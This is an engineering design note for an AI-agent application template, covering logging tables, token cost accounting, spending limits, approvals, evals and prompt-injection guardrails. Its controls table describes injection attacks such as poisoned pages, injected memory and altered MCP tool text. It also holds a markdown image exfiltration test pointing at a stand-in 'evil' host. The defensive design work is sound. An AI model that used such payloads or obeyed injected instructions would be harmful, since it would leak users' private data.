# 8. Control: traces, evals, guardrails, approvals, usage, limits

Checked 24 Dec 2026. Labels: **V** = I read the source/doc/registry; **C** = claimed by a vendor or post; **O** = my view. The SQL below is a design sketch; it has not been run.

## Recommendation

1. **Our Postgres rows are the log.** `runs` + `steps` + `usage_events` are the product's record. OpenTelemetry is one optional file that exports ids, counts and timings. No observability service in the template. Runner-up for a trace UI: Langfuse (heavy) or Phoenix (light, ELv2), by env var only.
2. **Money in our own ledger, integers, nano-USD.** Prefer the cost the router reports; else compute from a committed snapshot of models.dev. Runner-up price source: `@pydantic/genai-prices`.
3. **Limits = anchored windows (5 h + week) as counter rows**, reserve then settle, one statement. Not a sliding sum.
4. **Guardrails are code outside the model**: tool allow list by trust level, rule of two, approvals bound to exact arguments, egress control, budgets. Classifiers are an optional hook, never the boundary.
5. **Evals: files + the test runner we already have + a scripted fake model.** No eval framework. Runner-up: `vitest-evals`.

## Comparison: observability

| Tool | Version / date | Licence | Self-host needs | Template role | Negative evidence |
|---|---|---|---|---|---|
| Langfuse (owner ClickHouse) | `@langfuse/otel` 6.2.0, 2 Dec; repo pushed 23 Dec | MIT, `ee/` dirs separate (V LICENSE) | web + worker + Postgres + ClickHouse + Redis + S3 (V); 4 cores/16 GiB suggested (C) | external exporter | 2026 advisory: members could read stored provider keys |
| Arize Phoenix | `phoenix-client` 8.1.0, 8 Dec | **Elastic 2.0**, not open source: no offering it as a service (V) | one container + SQLite/Postgres (C) | dev-time viewer | 5 advisories 14–21 Dec 2026, incl. provider-key exfiltration |
| Laminar | `@lmnr-ai/lmnr` 0.9.13 | Apache-2.0 | Postgres + ClickHouse + Quickwit + 2 app images (V compose) | external | small (3.6k stars); 28 MB SDK |
| OpenLLMetry JS | 0.27.0, Jun 2026 | Apache-2.0 | SDK only | not needed with AI SDK | JS repo quiet since 18 Jun |
| Braintrust | 4.4.0 | SDK MIT/Apache; platform commercial | hosted | no | 30 MB SDK |
| LangSmith | 0.16.2 (SDK moved repo Oct) | SDK MIT; platform commercial | hosted | no | tied to LangChain |
| Helicone | pushed 11 Dec | Apache-2.0 | proxy + stores | **no** | Mintlify bought it 3 Mar 2026, maintenance mode (C, several sources) |
| Vercel Agent Runs | beta | hosted | Vercel only, appears automatically for **eve** projects (V) | no | not portable |

Links: https://langfuse.com/self-hosting · https://github.com/Arize-ai/phoenix/blob/main/LICENSE · https://github.com/lmnr-ai/lmnr · https://vercel.com/docs/agent-runs · https://www.mintlify.com/blog/mintlify-acquires-helicone

## Traces

**GenAI conventions** moved to https://github.com/open-telemetry/semantic-conventions-genai (v0.1.0, 21 Nov 2026). Every span and attribute I read is still **Development** (V), so names can change: keep the mapping in one file.
- Operations/spans: inference (`chat`), `invoke_agent`, `execute_tool`, plus plan, retrieval, memory, MCP and A2A.
- Attributes: `gen_ai.operation.name`, `gen_ai.provider.name`, `gen_ai.request.model`, `gen_ai.conversation.id`, `gen_ai.conversation.compacted`, `gen_ai.agent.name`, `gen_ai.tool.name`, `gen_ai.tool.call.id`, `gen_ai.usage.input_tokens`, `.output_tokens`, `.cache_read.input_tokens`, `.cache_write.input_tokens`, `.reasoning.output_tokens`, audio/image variants.
- Content (`gen_ai.input.messages`, `output.messages`, `system_instructions`, tool arguments/results) is **Opt-In**; `*_ref` variants point to external storage.

**AI SDK 7** (`ai` 7.1.20): telemetry moved to `@ai-sdk/otel` (1.0.211) + `registerTelemetry`. Once registered it is on for every call and **`recordInputs`/`recordOutputs` default to true** (V, https://ai-sdk.dev/docs/ai-sdk-core/telemetry). So the exporter file must set both false. **Test (O):** in-memory span exporter, run a turn whose prompt, system text, tool arguments, tool result and thrown error each carry a canary string, assert no span or event contains it.

**In the template:** the tables, a run viewer page, the usage page. **Exporter only:** OTel SDK, any vendor. Leave `@opentelemetry/*` uninstalled until asked, or behind one dynamic import.

```sql
create table runs (id uuid primary key, org_id text not null, user_id text, agent_id text,
  conversation_id uuid, parent_run_id uuid references runs, root_run_id uuid not null,
  trigger text not null, status text not null, stop_reason text,
  step_count int not null default 0, cost_nano_usd bigint not null default 0,
  saw_untrusted boolean not null default false, saw_private boolean not null default false,
  trace_id text, started_at timestamptz not null default now(), ended_at timestamptz);
create table steps (id uuid primary key, run_id uuid not null references runs on delete cascade,
  seq int not null, kind text not null,            -- model | tool | approval | compaction
  name text not null, status text not null, error_code text,
  message_id uuid,                                  -- text lives in messages/tool_calls, never here
  args_sha256 bytea, started_at timestamptz not null, duration_ms int,
  unique (run_id, seq));
```
Keeping text in product tables only gives one place to delete and encrypt (O).

## Usage

**Normalised shape** (V, `ai/src/types/usage.ts`): `inputTokens` = `noCacheTokens` + `cacheReadTokens` + `cacheWriteTokens`; `outputTokens` = `textTokens` + `reasoningTokens`. So never add reasoning or cache on top of the totals. The Anthropic adapter adds cache read/write into the input total (V). Traps:
- Audio is not in the shape; take it from `usage.raw`.
- Cache writes have two prices (5 min, 1 h); there is one `cacheWriteTokens`. Read the split from `raw` and test it (unverified that each adapter keeps it).
- Anthropic "advisor" iterations are left out of the top-level totals although they are billed, at another model's rate (V, adapter comment).
- OpenRouter's deferred-tools "universal" profile: token fields show only the **last** upstream turn, `cost` sums all turns (V). Tokens × price would undercount.

```sql
create table usage_events (
  id uuid primary key, org_id text not null, user_id text, run_id uuid, step_id uuid,
  provider text not null, model text not null, provider_request_id text,
  in_fresh int, in_cache_read int, in_cache_write int, out_text int, out_reasoning int,
  audio_in int, audio_out int, images int,
  cost_nano_usd bigint not null, cost_source text not null,  -- provider | computed | estimate
  price_version text, byok boolean not null default false, raw jsonb,
  created_at timestamptz not null default now(),
  unique (provider, provider_request_id));
```
Keep prices as integer micro-USD per million tokens (= pico-USD per token); cost = sum(tokens × price) / 1000, rounded up, in nano-USD.

**Cost sources**, in order: (1) OpenRouter returns `usage.cost` on every response now (V, `usage:{include:true}` is deprecated: https://openrouter.ai/docs/cookbook/administration/usage-accounting); (2) AI Gateway `providerMetadata.gateway.generationId` + `getGenerationInfo` (`totalCost`, `gatewayCost`, `isByok`) (V); (3) our table.

**Price tables:** models.dev (MIT, https://models.dev/api.json, 7.4 MB; input, output, cache_read, cache_write, reasoning, audio, tiers) — a script keeps only the configured models into a committed file, with a local override; price changes then show up in a diff. LiteLLM `model_prices_and_context_window.json` (MIT outside `enterprise/`, 6.6 MB); take the data only: the package was compromised on PyPI twice in 2026 (March, 21 Oct: https://docs.litellm.ai/blog/security-incident-oct-21-2026). genai-prices (MIT, npm 0.4.1, 4.2 MB, keeps price history). `tokenlens` is stale (Oct 2025).

**Reconcile:** a job compares our daily sum per provider with the router's figure (by generation id) and writes the difference as an adjustment row; never edit events. Direct-provider cost APIs: not checked.

## Limits

How the products do it (V):
- Claude: five-hour period **starts at the first message**, resets in full; weekly resets at a **fixed time assigned to the account**; some models have their own weekly limit; team plans add shared daily/weekly limits; credits continue after the limit. https://support.claude.com/en/articles/11647753
- ChatGPT/Codex: need allowance in both windows; the first request after a period ends starts the next; five-hour reset does not refill the week; models and effort consume at different rates. Pro and Business Premium have **no** five-hour window now. https://help.openai.com/en/articles/20001516

So: windows are anchored, not sliding; "percent left + reset time" is one row read. Model weight = price (optionally × a multiplier): the unit of every limit is nano-USD.

```sql
create table limit_buckets (
  id uuid primary key, org_id text not null,
  scope text not null, subject_id text not null,   -- org | member | agent | run
  kind text not null,                              -- 5h | week | month | life
  length interval,                                 -- null = never resets (run)
  cap bigint not null, used bigint not null default 0, held bigint not null default 0,
  starts_at timestamptz not null default now(), ends_at timestamptz,
  unique (scope, subject_id, kind));
create table reservations (
  id uuid primary key, run_id uuid not null, amount bigint not null,
  status text not null default 'held',             -- held | settled | expired
  expires_at timestamptz not null, lines jsonb not null); -- [{bucket, starts_at}]
```
A plan change updates `cap`. Week buckets get the account's fixed `starts_at`; advance by whole weeks.

**Reserve** (all buckets or none, one statement):
```sql
with b as (                         -- lock in one order: no deadlocks
  select * from limit_buckets where id = any($1::uuid[]) order by id for update),
e as (                              -- effective values after a lazy reset
  select id, cap, length,
    (ends_at is null and length is not null) or ends_at <= now() as fresh,
    used, held, starts_at, ends_at from b),
ok as (
  select coalesce(bool_and((case when fresh then 0 else used + held end) + $2 <= cap), false) as ok,
         count(*) = cardinality($1::uuid[]) as complete from e),
u as (
  update limit_buckets t set
    used      = case when e.fresh then 0  else t.used end,
    held      = case when e.fresh then $2 else t.held + $2 end,
    starts_at = case when e.fresh then now() else t.starts_at end,
    ends_at   = case when e.fresh then now() + t.length else t.ends_at end
  from e, ok where t.id = e.id and ok.ok and ok.complete
  returning t.id, t.starts_at)
insert into reservations (id, run_id, amount, expires_at, lines)
select $3, $4, $2, now() + $5::interval,
       jsonb_agg(jsonb_build_object('bucket', id, 'starts_at', starts_at))
from u having count(*) > 0 returning id;
```
No row back = refused; then select the blocking bucket with the latest `ends_at` for the message. `FOR UPDATE` under READ COMMITTED returns the newest committed row after waiting, which is what makes parallel calls safe. Weekly buckets need the `ends_at` expression changed to step from the anchor.

**Settle** (idempotent; `$2` = actual):
```sql
with old as (select * from reservations where id = $1 and status <> 'settled' for update),
r as (update reservations x set status = 'settled' from old where x.id = old.id
      returning old.amount, old.status as was, old.lines)
update limit_buckets b set
  held = b.held - case when r.was = 'held' then r.amount else 0 end,
  used = b.used + $2 - case when r.was = 'expired' then r.amount else 0 end
from r, jsonb_to_recordset(r.lines) as l(bucket uuid, starts_at timestamptz)
where b.id = l.bucket and b.starts_at = l.starts_at;
```
Settle does not lock the buckets in id order, so it can deadlock with a reserve: retry both on SQLSTATE 40P01, or add the same ordered `for update` CTE here.

If the window rolled over meanwhile, nothing changes there (the hold was wiped by the reset); `usage_events` still has the money.

**Dead runs:** a sweeper (and the refusal path) turns overdue `held` rows into `expired`, moving `amount` from `held` to `used` (assume it was billed). A late settle corrects it.

**Hard stops in a loop:** reserve before **every** model call, not per run; estimate = input tokens × price + `maxOutputTokens` × price, and pass that `maxOutputTokens` to the call so the estimate is a real ceiling. Also in code: max steps, max wall time, max depth and fan-out for subagents; children reserve against the root run's bucket too. A refusal ends the run with `stop_reason='limit'` and saves state.

**Test:** 50 parallel reserves against a cap for 10 must give exactly 10. PGlite serialises everything, so this test must run against real Postgres (O).

**Show:** `greatest(0, 1 - (used + held)::numeric / cap)` and `ends_at`; treat an ended window as 100 %. Never show the cap in dollars unless the product sells dollars.

## Selling, metering, own keys

- **Credits:** own `credit_grants(org_id, amount, expires_at, source, external_id unique)` + spend rows; a payment webhook only inserts a grant. Use as the fallback bucket after the windows.
- **Polar** (`@polar-sh/sdk` 1.9.0): meters, credits, ingestion; **does not block** at zero, events are always accepted (V https://polar.sh/docs/features/usage-based-billing/credits). The gate stays ours.
- **Stripe:** token billing is now **through Metronome, public preview** (V https://docs.stripe.com/billing/token-billing). A second account and product; do not build the template on it. `@stripe/ai-sdk` 0.1.4 / `@stripe/token-meter` 0.1.1 are early.
- Send usage out through an outbox with the event id as idempotency key.
- **Own keys (BYOK):** AES-256-GCM with `node:crypto`; master key in env; columns `ciphertext, iv, tag, key_version, last4`; org id + row id as authenticated data; never returned, never in logs/telemetry/sandbox. A stored key goes only to its provider's fixed base URL: a user-set base URL with a shared key is the Phoenix bug above. BYOK usage is recorded with `byok=true` and skips money limits, not step limits.

## Guardrails

**Proven:** nothing detects prompt injection reliably. "The Attacker Moves Second" (Oct 2025, authors from OpenAI, Anthropic, DeepMind) broke 12 published defences, most above 90 % (C, summary at https://simonwillison.net/2025/Nov/2/new-prompt-injection-papers/). What holds is removing capability:
- **Lethal trifecta / Meta's rule of two:** a run should not at once (a) read untrusted input, (b) reach private data or systems, (c) change state or talk to the outside. With all three, a human approves.
- **CaMeL** (https://arxiv.org/abs/2503.18813): 77 % of AgentDojo tasks with provable security vs 84 % undefended (V abstract). Research code (https://github.com/google-research/camel-prompt-injection, last push Jun 2025), not a library.
- **Dual LLM:** quarantined reader with no tools returns schema-bound values. Cheap to offer as a helper for web/email/document reading; free-text fields stay tainted.
- **Taint:** two booleans on the run (`saw_untrusted`, `saw_private`), set by tool metadata, inherited by subagents, memory entries and artifacts, never cleared by summarising. Full value-level label tracking: leave out.

**Classifiers**

| Model / API | Licence / access (V, HF) | Note |
|---|---|---|
| OpenAI `omni-moderation-latest` | free endpoint (V docs) | content harm, not injection; sends text out |
| gpt-oss-safeguard-20b | Apache-2.0, ungated | own policy text; needs a GPU server |
| Llama Guard 4 12B, Prompt Guard 2 86M | Llama licence, gated | PurpleLlama repo |
| ShieldGemma 2 | Gemma terms, gated | older |
| protectai deberta-v3 injection v2 | Apache-2.0, ungated | small; classifier, bypassable |

`@openai/guardrails` 0.4.0 (MIT, 23 Dec) wraps checks around OpenAI calls; not needed. Ship one `moderate(input|output)` hook, default off.

**PII:** first do not copy text (ids in logs). Masking: a few regexes for keys/tokens/emails in error strings; Presidio (MIT, now github.com/data-privacy-stack/presidio) is a Python service, leave it out.

**Lists, current editions:** OWASP LLM Top 10 **2026** (Aug): 01 Prompt Injection, 02 Sensitive Information Disclosure, 03 Excessive Agency, 04 Supply Chain, 05 Data and Model Poisoning, 06 Unbounded Consumption, 07 Misinformation, 08 Hidden Context Exposure, 09 Vector and Embedding Weaknesses, 10 Improper Output Handling (V via https://www.zscaler.com/zpedia/owasp-top-10-llm-applications; official page https://genai.owasp.org/resource/owasp-genai-llm-top-10-2026/). Agentic Top 10 2026: ASI01 Goal Hijack, 02 Tool Misuse, 03 Identity and Privilege Abuse, 04 Agentic Supply Chain, 05 Unexpected Code Execution, 06 Memory and Context Poisoning, 07 Insecure Inter-Agent Communication, 08 Cascading Failures, 09 Human-Agent Trust Exploitation, 10 Rogue Agents.

### Controls

Each tool declares `risk` (read, safe_write, draft_only, confirm, deny; undeclared = confirm) and `reads_untrusted` / `reads_private`; `policy()` reads only these and the run's flags.

| Threat | Control | Lives in | Test proves it |
|---|---|---|---|
| Injection triggers an action (ASI01) | rule of two on taint flags → approval | one `policy()` function before every execute | fake model reads a poisoned page, calls `send`: run pauses |
| Exfiltration via rendered output | no remote images/links auto-loaded; CSP; sanitised markdown | renderer + headers | output with `![](https://evil/?q=)` causes no request |
| Exfiltration via fetch/tools/sandbox | deny-by-default egress, private IP block, re-check redirects | fetch wrapper, sandbox network | fetch of metadata IP and redirect to it fail |
| Excessive agency | per-agent allow list; tools get the user from the session, never from arguments | tool registry | model passes another org's id: denied |
| Changed or replayed approval | DB row bound to args hash, single use, expiry | approvals table | edit args, replay, late approve: all refused |
| Runaway cost | reservations, step/depth caps | DB + loop | looping fake model stops at cap |
| Secrets/text leaking to telemetry | content recording off | telemetry file | canary test |
| Poisoned memory (ASI06) | memory keeps source and taint; tainted never becomes instructions | memory write path | injected "remember…" stays quoted data |
| Malicious MCP server / changed tool text | user-added servers untrusted; pin hash of tool definitions, re-approve on change | MCP client | mutate description: tool disabled |
| Model-written code (ASI05) | sandbox with no host secrets | sandbox adapter | env canary unreadable |
| Cross-tenant retrieval | org filter in the SQL, not the prompt | query layer | two-tenant test |

## Human in the loop

**AI SDK 7** (V): `toolApproval` on the call (`needsApproval` deprecated); in `useChat` the history is client-controlled; `experimental_toolApprovalSecret` HMACs **approvalId, toolCallId, toolName, input hash** (V https://github.com/vercel/ai/blob/main/packages/ai/src/generate-text/tool-approval-signature.ts). It does **not** bind user, org, expiry or single use. Use it if convenient; the authority is our row, and history is loaded from the database.

```sql
create table approvals (id uuid primary key, org_id text not null, run_id uuid not null,
  tool_call_id text not null, tool text not null, args jsonb not null, args_sha256 bytea not null,
  summary text not null,            -- built by our code from args, not by the model
  status text not null default 'pending',  -- pending|approved|denied|expired|used
  requested_for text, approver_role text not null, decided_by text, decided_at timestamptz,
  expires_at timestamptz not null, unique (run_id, tool_call_id));
create table approval_rules (id uuid primary key, org_id text not null, user_id text not null,
  agent_id text not null, tool text not null, match jsonb not null,  -- exact values or path/host prefix
  tool_version text not null, expires_at timestamptz not null);
create table audit_log (id bigserial primary key, org_id text not null, actor text not null,
  action text not null, target text not null, data jsonb not null, at timestamptz default now());
```
Execute only through `update approvals set status='used' where id=$1 and status='approved' and args_sha256=$2 and expires_at>now() returning id`. Approver defaults to the run's owner; tools marked `destructive`/`spend` may require an admin, optionally not the requester. "Always allow": only for tools marked rememberable, explicit argument match, per agent, expiring, void when the tool definition changes, ignored while the run is `saw_untrusted` and the tool is outbound. Audit: insert-only (revoke update/delete from the app role).

## Evals and tests

| Option | State | Verdict |
|---|---|---|
| evalite 0.19.0 | **deprecated, repo archived 9 Nov 2026**; author points to Langfuse (V) | no |
| vitest-evals 0.19.0 | Apache-2.0, Sentry, 1 Dec | runner-up |
| promptfoo 0.128.0 | MIT, now part of OpenAI (V README); 36 MB | on-demand red team via `bunx`, not a dependency |
| autoevals 0.6.2 | MIT, Braintrust; defaults to Braintrust gateway unless base URL set (V) | copy a judge prompt instead |
| @mastra/evals 1.10.15 | Apache-2.0 | only with Mastra |

Design (O):
- `evals/cases/*.ts`: input, seeded data, expected tool calls, code graders (tool and args, no forbidden tool, citation exists, schema, cost and step ceilings).
- **Gate:** scripted model, `MockLanguageModelV4` + `simulateReadableStream` from `ai/test` (V https://ai-sdk.dev/docs/ai-sdk-core/testing). One `FAKE_MODEL=script` provider so Playwright gets the same, with no key.
- **Recorded:** a `wrapLanguageModel` middleware writes stream parts to JSON keyed by a hash of the request; a miss fails. Redact before committing.
- **On demand:** `bun run eval --model=…` against a real model; the judge is one function with a rubric and a schema; report pass rate over N runs, cost and latency; compare with a committed baseline. Real-model evals never gate the push.
- Scripted models test **our** code (policy, limits, approvals), not model quality.

## Leave out

Trace storage/UI beyond a run page; any observability SDK by default; eval framework; local classifier models; Presidio; CaMeL-style interpreter; value-level taint; a policy engine or DSL; sliding-window sums; Redis; Stripe Metronome; auto-reload of credits; hash-chained audit log.

By level: **Chat**: runs/steps, usage, limits, BYOK optional, safe rendering, fake model. **Agent**: + approvals, taint, egress, rules. **Assistant/team**: + memory taint, subagent budgets. **Factory**: + sandbox egress and secret isolation, per-run money cap.

## Not verified

SQL not executed (especially `FOR UPDATE` + update in one statement: run the 50-parallel test first). Langfuse sizing; Phoenix footprint; Helicone state is from third-party pages quoting Mintlify; Braintrust/LangSmith self-host terms not checked; Meta rule-of-two text read only via secondary summaries; OWASP LLM list read from a secondary page; whether `recordInputs:false` also removes tool arguments and error text (the canary test answers it); 1 h cache-write split in `raw`; direct providers' cost-report APIs; GPU needs of gpt-oss-safeguard.
